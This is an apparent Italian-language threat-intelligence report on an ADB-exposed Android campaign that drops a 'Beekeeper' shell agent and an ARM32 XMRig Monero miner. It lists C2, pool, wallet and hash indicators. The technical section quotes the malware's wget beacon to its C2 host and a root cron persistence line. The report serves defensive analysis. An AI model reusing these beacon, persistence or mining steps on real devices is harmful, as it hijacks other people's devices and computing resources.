# 06 — Beekeeper ADB Stage-1 & Custom ARM32 XMRig (`93.115.172[.]195`)

## Sommario
Campagna **Android ADB (`5555/tcp`)** catturata il `2026-12-06T03:08 UTC` tramite `adb push` di due file in `/data/local/tmp/`:
1. **`adb_bk_5ce0ecba.sh`** (`.bk`, `2.398 B`): dropper/agent shell autodenominato **`Beekeeper stage-1`** (`CODE=BEEWAVE1`, compatibile `busybox`/`toybox`).
2. **`adb_bkx_1517ce40.elf`** (`.bkx`, `2.241.948 B`): binario **XMRig** statico ARM32 compilato il **`Dec 5 2026`** con `GCC (Debian 14.2.0-19)` per mining Monero (`RandomX`).

## Indicatori (IoC)
- **Operatore ADB & C2 Beekeeper**: `93.115.172[.]195` — HTTP C2 `http://93.115.172[.]195:18443` (`/join`, `/report`)
- **Campaign Code / Token**: `BEEWAVE1` / `3731396451075829`
- **Mining Pool**: `45.32.65[.]138:3333` (`--donate-level 1 --cpu-max-threads-hint=50`)
- **Monero Wallet**: `87ganx8p383fkVKWU9vuckX9bFHixueWbMWzVfYftFRDRNHkNazVE737kDqW24FxiD2oPbsFj3amvBJFU2UHUc7QME3Paun`
- **SHA-256 (`.bk` script)**: `5ce0ecba24c121691fbfc0821bdafb2b6d24f54ea121b0801e3f23e0a909b789`
- **SHA-256 (`.bkx` ELF ARM32 XMRig)**: `1517ce40463359b9c9503b5aa58c45821a0fcd047e19eb5a38e794d8d4444b1f`

## Analisi tecnica (`adb_bk_5ce0ecba.sh`)
- **Arch detection**: mappa `uname -m` in `arm64`, `arm7`, `arm`, `x64`, `i686` e usa la label come password worker (`-p $A`).
- **Self-enrollment & Keepalive**: se `TOK=nopre`, invia fingerprint JSON a `POST $C2/join`; altrimenti esegue beacon periodico `wget -qO /dev/null "$C2/report" --post-data="t=$TOK"` ogni `60s`.
- **Persistenza**: se `/etc/cron.d` è scrivibile, installa `/etc/cron.d/.bk` (`*/30 * * * * root /data/local/tmp/.bk agent`).
- **Toybox foreground keeper (`fg`)**: supporta modalità foreground per dispositivi Android `toybox` dove i processi in background vengono terminati alla chiusura della sessione ADB.

## File archiviati
- `adb_bk_5ce0ecba.sh` — script originale in chiaro (`chmod 400`).
- `adb_bkx_1517ce40.elf` — solo nel vault privato (escluso dal repo pubblico via `.gitignore`).
